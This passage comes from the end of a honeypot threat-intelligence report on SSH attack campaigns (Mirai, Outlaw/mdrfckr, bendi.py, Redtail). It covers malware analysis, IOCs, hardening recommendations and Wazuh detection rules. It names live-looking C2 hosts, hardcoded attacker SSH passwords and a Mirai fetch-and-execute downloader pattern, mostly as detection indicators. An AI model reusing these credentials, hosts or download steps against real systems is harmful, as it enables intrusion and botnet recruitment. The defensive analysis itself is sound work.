These files were uploaded as discrete artifacts rather than hardcoded into session commands, indicating attacker tooling that reads credentials from disk for use in lateral movement or credential-stuffing scripts. The `Aa@123456` pattern is specifically constructed to satisfy common enterprise password complexity requirements, suggesting deliberate targeting of cloud and corporate environments.

#### 8.5.9 Mirai Downloader Shell Script

Shell script `6a51fd1a` is the Mirai multi-architecture download orchestrator captured from the honeypot session. The script iterates across 16 CPU architectures (mips, mipsel, sh4, x86, armv6l, i686, powerpc, i586, m68k, sparc, armv4l, armv5l, armv7l, i486, powerpc-440fp, x86_64), downloading and executing the corresponding binary from `http://45.81.234.64/[arch]` for each. The script uses `wget` with `curl` as fallback, self-deletes each binary after execution (`rm -rf [arch]`), and uses `busybox` as a fallback executor for environments without standard shell tools. This represents the complete Mirai propagation script — the full scope of architecture coverage (16 targets) is broader than the 5 architectures observed in active download sessions, indicating the script was deployed against this honeypot but only partially executed before session termination.

#### 8.5.10 mdrfckr RSA Public Key — Physical Artifact Confirmed

File `a8460f44` contains the complete mdrfckr RSA public key, matching byte-for-byte the key documented in §6.3 and listed in §8.2. The key comment field (`mdrfckr`) is preserved in the uploaded file, confirming the campaign operator distributes the key as a named, standalone artifact rather than an inline string within session commands. This distinction is operationally significant: uploading the key as a file enables mass injection into `authorized_keys` across all compromised nodes without re-embedding the key string in each attack session. Cowrie's capture of the file as a download artifact provides independent confirmation of the key's role as a delivered payload, separate from and corroborating session-level activity.

#### 8.5.11 Additional IOCs Extracted via Static Analysis

The following IOCs were not present in session logs and were identified exclusively through static analysis:

| Indicator | Type | Source Binary | Notes |
|---|---|---|---|
| `51.75.118.169:20037` | IP:Port | `45bff40a` (Go DDoS binary) | Probable C2 endpoint for DDoS operator |
| `sou.pp.ua` | Domain | `95751fb3` (bendi.py) | Central deduplication and tracking API |
| `LeitboGi0ro` | SSH Credential | `95751fb3` (bendi.py) | Hardcoded password — not in RockYou |
| `123@@@` | SSH Credential | `95751fb3` (bendi.py) | Hardcoded password |
| `beary` | Threat actor alias | `45bff40a` (Go DDoS binary) | Windows developer username from build path |
| Redtail cryptominer | Campaign | `783adb7a` (dropper script) | Previously undocumented Campaign 7 |
| `dbus-helper` / `dbus-org.freedesktop.Network` | Persistence disguise | bendi.py v2 | komari-monitor installed under fake D-Bus service name to evade detection |

---

## 9. Recommendations

### Recommendation 1 — Disable Password Authentication on SSH
**Priority:** Critical | **Effort:** Low (5 minutes)

**Risk addressed:** 93,976 credential attempts using automated breach-list tools, with a 78.9% RockYou match rate confirming password-based access is the primary attack vector.

**Action:** Set `PasswordAuthentication no` and `ChallengeResponseAuthentication no` in `/etc/ssh/sshd_config`. Enforce SSH key-only authentication across all internet-exposed servers. Audit existing `authorized_keys` files for the mdrfckr/Outlaw backdoor key (`ssh-rsa AAAAB3NzaC1yc2EAAAABJ...KPRK+oRw== mdrfckr`) and remove any matching entries immediately.

---

### Recommendation 2 — Deploy Automated Brute Force Blocking
**Priority:** High | **Effort:** Low (10 minutes)

**Risk addressed:** Sustained high-volume credential attacks averaging 44,729 events per day (939,329 events over 21 days), peaking at 429,301 on May 25.

**Action:** Deploy fail2ban or equivalent with a ban threshold of 5 failed attempts within 60 seconds, ban duration of 24 hours minimum. Add the following as permanent blocks: `102.113.245.130`, `202.29.70.1`, `176.65.139.213`. Integrate AbuseIPDB API for real-time IP reputation checking on new connections.

---

### Recommendation 3 — Move SSH to a Non-Standard Port
**Priority:** High | **Effort:** Low (5 minutes)

**Risk addressed:** 95,579 automated scan connections targeting port 22 specifically.

**Action:** Move SSH from port 22 to a port above 1024 (e.g., 22222). Redirect port 22 to a honeypot or drop traffic entirely. This single change eliminates the majority of automated scan traffic.

---

### Recommendation 4 — Implement Campaign-Specific Detection Rules
**Priority:** High | **Effort:** Medium

**Risk addressed:** Seven distinct attack clusters operating with unique, detectable signatures that generic IDS rules miss.

**Action:** Deploy the following detection rules in your SIEM:

- Alert on any authentication attempt using username `mdrfckr` or credential `345gs5662d34` — zero false positive risk
- Alert on any authentication attempt using credentials `LeitboGi0ro` or `123@@@` — bendi.py worm indicators confirmed via static analysis
- Alert on presence of the mdrfckr/Outlaw RSA public key in any `authorized_keys` file
- Alert on outbound connections to `45.81.234.64`, `sexy.pp.ua`, or `sou.pp.ua` — confirmed malicious infrastructure
- Alert on commands matching `echo -e "\x6f\x6b"` — mdrfckr shell probe with 51,938 observed occurrences
- Alert on `bash <(curl ... komari-monitor ...)` pattern or services named `dbus-helper` or `dbus-org.freedesktop.Network` (bendi.py v2 persistence disguise)

Detection rules are available at `/siem/rules/` in the project repository.

---

### Recommendation 5 — Integrate Honeypot-Derived Threat Intelligence
**Priority:** Medium | **Effort:** High

**Risk addressed:** Of the top 100 attacking IPs ranked by total event count across the 21-day collection period, 99 were already flagged in AbuseIPDB with a confidence score of ≥50 at time of analysis (via `ioc_export.py` — full results at `/docs/ioc-ips.csv`). Proactive threat feed integration would have blocked the majority of attacks before authentication was even attempted.

**Action:** Subscribe to AbuseIPDB, Shodan Monitor, or equivalent threat intelligence feeds. Automate daily ingestion of known-malicious IP lists into firewall block rules. Consider deploying a permanent Cowrie honeypot instance as a threat intelligence sensor.

---

## 10. Conclusion

Over a 21-day collection period from May 13 to June 3, 2026, this honeypot captured 939,329 attack events from 2,685 unique IP addresses across 101 countries. Seven distinct attack clusters operated concurrently: the mdrfckr/Outlaw botnet injecting a shared SSH backdoor key across 1,342 compromised nodes — a long-running campaign first documented publicly in 2018 and most recently attributed to the Outlaw/Dota botnet family by Kaspersky in April 2025 — a Mirai variant staging architecture-specific binaries from high-confidence malicious infrastructure at 45.81.234.64, the bendi.py cryptomining worm propagating across Oracle Cloud infrastructure using hardcoded credentials and a central deduplication API at `sou.pp.ua`, the komari-monitor cluster (confirmed as the persistence layer of the bendi.py operation) deploying a server-monitoring agent and phoning home to `https://sexy.pp.ua`, the Redtail cryptominer targeting cloud hosts with architecture-adaptive binaries and self-cleaning droppers, a high-volume generic credential-stuffing cluster, and the May 25 carpet-bombing operation in which two IP addresses generated 429,301 events in a single day through nine hours of sustained high-volume attacks. Of the top 100 attacking IPs by event count, 99 were already flagged in AbuseIPDB at time of analysis, validating that the overwhelming majority of inbound connections originated from known-bad infrastructure.²

> ² AbuseIPDB API enrichment via ioc_export.py — full results at `/docs/ioc-ips.csv`. Malicious classification threshold: ≥50 confidence score. Top 100 ranked by total event count across the 21-day collection period.

Static analysis of the 42 complete captured binaries produced findings not recoverable from session logs alone. The 25 Mirai-family x86-64 binaries share an identical section header truncation offset (30,304,408 bytes) across all variants, confirming a unified packer or builder tool. The Go DDoS binary (`45bff40a`) revealed a previously undocumented C2 endpoint (`51.75.118.169:20037`) and a Windows developer build environment with alias `beary`. The bendi.py Python scripts confirmed that Campaigns 4 and 5 are a single unified operation explicitly targeting Oracle Cloud IP space — the same address space on which this honeypot resided — explaining the campaign's presence in the dataset. The Redtail dropper established a seventh campaign invisible to behavioral analysis alone. Seven discrete credential files uploaded as artifacts — including `root:raspberry`, `root:toor`, and the complexity-policy-compliant `Aa@123456` — confirmed that attacker tooling treats credential lists as disk-resident payloads rather than in-memory strings.

To contextualize the risk for defenders: had this been an unprotected production server rather than a honeypot, the mdrfckr/Outlaw campaign would have established permanent backdoor access within seconds of the first successful login. The Mirai variant would have enrolled the server into a DDoS botnet. The bendi.py campaign would have consumed server CPU resources for cryptocurrency mining while simultaneously propagating to other Oracle Cloud hosts — using the compromised server as a new attack node against other targets. The Redtail campaign would have deployed a self-deleting cryptominer leaving minimal forensic trace. All four payload campaign outcomes would have occurred within the first 48 hours of exposure. The May 25 carpet-bombing campaign would have caused sustained service degradation for nine consecutive hours.

For defenders, the data is unambiguous: password-only SSH authentication without compensating controls is no longer a defensible security posture for internet-exposed servers. 93,976 credential attempts and a 78.9% RockYou wordlist match rate prove that attackers are not guessing — they are running optimized, breach-derived and campaign-specific credential lists at machine speed. The path forward is key-only authentication, aggressive rate limiting, real-time threat feed integration, and campaign-specific detection rules for indicators including the mdrfckr/Outlaw RSA key, `345gs5662d34`, `LeitboGi0ro`, `123@@@`, and C2 hosts `45.81.234.64`, `sexy.pp.ua`, and `sou.pp.ua`. Honeypot-derived threat intelligence transforms this noise into actionable defense: organizations that instrument their perimeters to capture, classify, and share attacker behavior proactively will detect campaigns in progress — before persistence is established and before payloads execute.

---

## Appendix A: Tools Used

| Tool | Version | Purpose |
|---|---|---|
| Cowrie | 2.9.19.dev24+g3a66dd2d3 | SSH Honeypot |
| Wazuh | 4.9.0 | SIEM and alerting |
| Filebeat | 7.17.28 | Log shipping (replaced by push_to_opensearch.py) |
| Tailscale | Latest (verified June 2026) | Secure tunnel |
| Python | 3.10 | Log analysis scripts |
| file (binutils) | Ubuntu 22.04 system | File type identification of captured binaries |
| strings (binutils) | Ubuntu 22.04 system | Readable string extraction from binaries |
| readelf (binutils) | Ubuntu 22.04 system | ELF header and section analysis |

---

## Appendix B: Captured Malware File Hashes (IOC Master List)

Cowrie captured 62 artifacts during the 21-day collection period. Files are named by their SHA-256 hash at time of capture. The 20 `tmp*` files represent incomplete or interrupted download attempts.

**B.1 Complete SHA-256 Hash List (42 complete files)**

```
0029c449ebfb124513326af650dad34a38140de6ee99b180175c7fbc56e487d3
00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730
01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b
048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7
062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a
0a2a7ec72a49541af8fd01e83438d96bba568c816ae1f123056a4e959d120425
185af45f10ba68b97d7a6e3ccebd55bf7cb457f905a00eb39485a054d128182c
1c08cfd3e7af0d11f17753613fc47ce8bcfd90c938b75af5adb079fdfbf0ee8e
2773c1a142df303740724e10a44302970ffcdab1595c199a9da2339a5b619138
306f0c79ad9ee76e996556f909306fda5704b456d670aa9daeb54760b4b5e4f6
3625d068896953595e75df328676a08bc071977ac1ff95d44b745bbcb7018c6f
45bff40a22d87575c6dd47fb5a1cdade428c08771f50c357ac9001f3f6f1279a
535760e630fb32e12ae10359225e219a98131afd47484bd64cd5c83b29940e29
59c29436755b0778e968d49feeae20ed65f5fa5e35f9f7965b8ed93420db91e5
61313b582ba8fa8ba6a819fd4a960d51e7c92324efe8c0f5294c651f26223753
64b8416c418c265ee1a7999470d9f688ad8204c1d85341e270e23649ee21e11b
678aaed50cc6993016653b501585bc4073a60c36c3301a1a45c5fa6c39cdceb3
6a51fd1a8e7c45633fc4ca2b49a616326089d12a737720396c50f3484e178dae
72ce5b00ca4bfa0c18fcdf03a15e5391a85d81300783626598fe7e022e0ec538
74faac7a44a5ddf953e65e67d19f1a42dc3f24627b8cf8dd0f0e051ca6731b0d
768fa265ab49cb9a2486a04fd03c5ec31fe98111853387f8efd06396fb34af78
783adb7ad6b16fe9818f3e6d48b937c3ca1994ef24e50865282eeedeab7e0d59
7aaa1dda3d5d8d625bf2b32f48ba858d2e35a5081ec177907f6994ed381b4e6c
8b19f9f4ebe05047321d306bc3e5485b38fadd28b9dc5a78a522f2c80db7d17c
94f2e4d8d4436874785cd14e6e6d403507b8750852f7f2040352069a75da4c00
9e5b93d3095f577136717e6aae8b51fea50d66ef9123eedccfc23b8faebf6d6c
9f919c03bcf59a2112d374012505cbad5ae9d598b86b238c66d37ca301de7fcf
a19db3d3c0a66608e9ab3652aaf2cfde36328111f9b3423d999e2ecdbc9e0ffe
a58080863e501b1e93337d702fdeb425c91ab23a081b59deb87b03aab784002a
a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2
b1633346a694467b99d9596fe36d0cc88ff1f82f8e86f1c53d3218de1839a43e
bd968c72a082d26486ae6b26371f63ad7e61a304755537a0849233c1811ea94e
c4dde645ff4fea90df0bdad4030a21ad7d49f82780cf37957a4879f9bab66e97
c671c9bfc3554c4deac3b66fc68719e99a6341bcc3e72d62852874e02983cd83
c7cdaa97f08a7144de4da4e80a75ed42d181481b262084d3ff700e974a5a8045
d2ef814448347cb299ec2aeb4dfc72856d4ee9abdcd0171ab5ef0bef2d7cf5f1
d46555af1173d22f07c37ef9c1e0e74fd68db022f2b6fb3ab5388d2c5bc6a98e
dbb7ebb960dc0d5a480f97ddde3a227a2d83fcaca7d37ae672e6a0a6785631e9
e2f4d712f1d1e71c785efdf61270faab95f13efc41e3a8e7c3112084d18f884b
e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
e59b9bc454ef9addbcbe3814f6de5c7a90e0a6221d1779d577da686e6875454c
fea14750843a3871842f948c54e0643fd95a0ab341be4474f119e23e8a2a4a05
```

**B.2 Notable Hash Annotations**

- `a8460f44...` — mdrfckr/Outlaw RSA public key (OpenSSH format, content verified)
- `783adb7a...` — Redtail cryptominer dropper (bash script)
- `45bff40a...` — Go DDoS tool with embedded C2 `51.75.118.169:20037`
- `95751fb3...` — bendi.py worm (heavily obfuscated Python, 15,248-char lines)
- `6a51fd1a...` — Mirai 16-architecture download orchestrator (bash script)
- `e3b0c442...` — Empty file (well-known SHA-256 of null content — failed download artifact)
- `7aaa1dda...` — HTTP 404 response (Mirai binary removed from C2 before download)
- `0a2a7ec7...` / `535760e6...` / `74faac7a...` / `9f919c03...` / `fea14750...` / `185af45f...` / `a19db3d3...` — Credential files uploaded as discrete artifacts (root:server, root:toor, root:raspberry, root:master, root:webmaster, root:admin123, Aa@123456)

**B.3 Incomplete Download Artifacts (20 temporary files)**

`tmp0l9lwby3, tmp4kaab9we, tmp4vmb2_3j, tmp7oqopa0b, tmp94i_u211, tmp9gdovj79, tmp9hr2efy8, tmpam_mve13, tmpbhduotp2, tmpg2olkzhx, tmphg421so8, tmpidsb16ga, tmpilngu43b, tmpiqhlp4u3, tmpml4_wm1w, tmpqvoneub3, tmprnfcogpt, tmps6h2tynm, tmpt1y7lvyv, tmpxltdcz5w`

---

## Appendix C: Wazuh Detection Rules

All rules are available as deployable XML at `/siem/rules/` in the project repository.

**Phase 1 — Baseline Rules (Universal SSH Attack Patterns)**

| Rule ID | Level | Description | MITRE Technique | Campaign |
|---|---|---|---|---|
| 200001 | 10 | SSH brute force — more than 5 failed logins from same IP in 60 seconds | T1110.001 | — |
| 200002 | 12 | SSH login success after multiple failures — credential stuffing success indicator | T1078 | — |
| 200003 | 14 | Post-login system enumeration — uname, whoami, id executed within same session | T1082 | — |
| 200004 | 15 | SSH authorized_keys modification — potential backdoor key injection | T1098 | — |

**Phase 2 — Campaign-Specific Rules (Derived from Observed Data)**

| Rule ID | Level | Description | MITRE Technique | Campaign |
|---|---|---|---|---|
| 200005 | 15 | mdrfckr username detected — campaign-specific indicator, zero false positive risk | T1078 | mdrfckr/Outlaw |
| 200006 | 15 | mdrfckr SSH key injection — canonical RSA key fingerprint detected in authorized_keys | T1098 | mdrfckr/Outlaw |
| 200007 | 15 | Mirai hardcoded credential — username or password 345gs5662d34 detected | T1110.001 | Mirai |
| 200008 | 14 | Mirai C2 contact — outbound connection attempt to 45.81.234.64 | T1105 | Mirai |
| 200009 | 13 | bendi.py deployment chain — apt-get + wget + python3 execution sequence detected | T1496 | bendi.py |
| 200010 | 13 | komari-monitor installer — curl pipe to bash targeting komari-monitor GitHub repository | T1059 | komari |
| 200011 | 12 | mdrfckr shell probe — hex-encoded ok probe \x6f\x6b detected post-login | T1059 | mdrfckr/Outlaw |

---

## Appendix D: References

**Frameworks and Standards**

- MITRE ATT&CK Framework v16: https://attack.mitre.org
- TLP (Traffic Light Protocol) 2.0 definitions: https://www.cisa.gov/tlp

**Tools and Platforms**

- Cowrie SSH Honeypot documentation: https://cowrie.readthedocs.io
- Wazuh SIEM documentation: https://documentation.wazuh.com
- AbuseIPDB threat intelligence database: https://www.abuseipdb.com
- ipinfo.io geolocation API: https://ipinfo.io
- VirusTotal IP reputation (45.81.234.64): https://www.virustotal.com/gui/ip-address/45.81.234.64

**Threat Intelligence — Campaign Attribution**

- Kaspersky Securelist — Outlaw Botnet Analysis (April 29, 2025): https://securelist.com/outlaw-botnet/116444/
- port22.dk — mdrfckrs Part One (May 8, 2024): https://blog.port22.dk/mdrfckrs-part-one/
- port22.dk — mdrfckrs Part Two (July 5, 2024): https://blog.port22.dk/mdrfckrs-part-two/
- Edie, M. — Honeypot Diaries: SSH Authorized Keys (April 16, 2023): https://blog.edie.io/2023/04/16/honeypot-diaries-ssh-authorized-keys/
- jakob.space — Investigating a Backdoor.SH.SHELLBOT.AA Infection (January 22, 2020): https://jakob.space/blog/investigating-a-shellbot-aa-infection.html
- Palo Alto Unit 42 — Redtail: Unique Samples and Techniques in a New Cryptominer: https://unit42.paloaltonetworks.com/redtail-cryptominer/

**Threat Intelligence — Credential Intelligence**

- RockYou password dataset (SecLists): https://github.com/danielmiessler/SecLists
- Mirai botnet technical analysis (Krebs on Security, 2016): https://krebsonsecurity.com/2016/10/source-code-for-iot-botnet-mirai-released/
- Mirai hardcoded credential list (original source): https://github.com/jgamblin/Mirai-Source-Code
- ipinfo.io GeoIP accuracy documentation: https://ipinfo.io/accuracy

**Prior Public Reporting on Observed Campaigns**

- **mdrfckr/Outlaw botnet:** Attributed to the Outlaw botnet (also tracked as Dota) by Kaspersky GERT in April 2025. The campaign's SSH key has been in active use since at least July 2018 per VirusTotal first-seen records. This dataset documents the campaign's Go-based toolchain (SSH-2.0-Go) — a tooling evolution from the libssh_0.9.6 client documented in prior reporting — and provides large-scale botnet node count data (1,342 source IPs, 6,273 confirmed injections) from a single sensor over 21 days.
- **345gs5662d34 credential:** Hardcoded Mirai botnet credential. Appears in the original Mirai source code credential list released 2016 (referenced above).
- **bendi.py:** No prior public threat intelligence reporting identified at time of publication. Static analysis revealed the campaign targets Oracle Cloud IP space specifically and uses `sou.pp.ua` as a central deduplication API, with Telegram for real-time C2 notification.
- **komari-monitor:** The komari-monitor project is a legitimate open-source server monitoring tool on GitHub. Its use as an unauthorized persistent access mechanism, with the C2 callback at `https://sexy.pp.ua`, has been confirmed as a novel abuse pattern. Static analysis established that komari-monitor deployment is the persistence stage of the bendi.py worm operation — not an independent campaign.
- **Redtail cryptominer:** Documented by Palo Alto Unit 42 as a cloud-targeting cryptominer. Identified in this dataset through static analysis of dropper script `783adb7a`. Constitutes Campaign 7, not identified during initial behavioral analysis.

**Project Repository**

- honeypot-soc-lab GitHub repository: https://github.com/seif999999/honeypot-soc-lab
- Analysis scripts: https://github.com/seif999999/honeypot-soc-lab/tree/main/analysis
- Detection rules: https://github.com/seif999999/honeypot-soc-lab/tree/main/siem/rules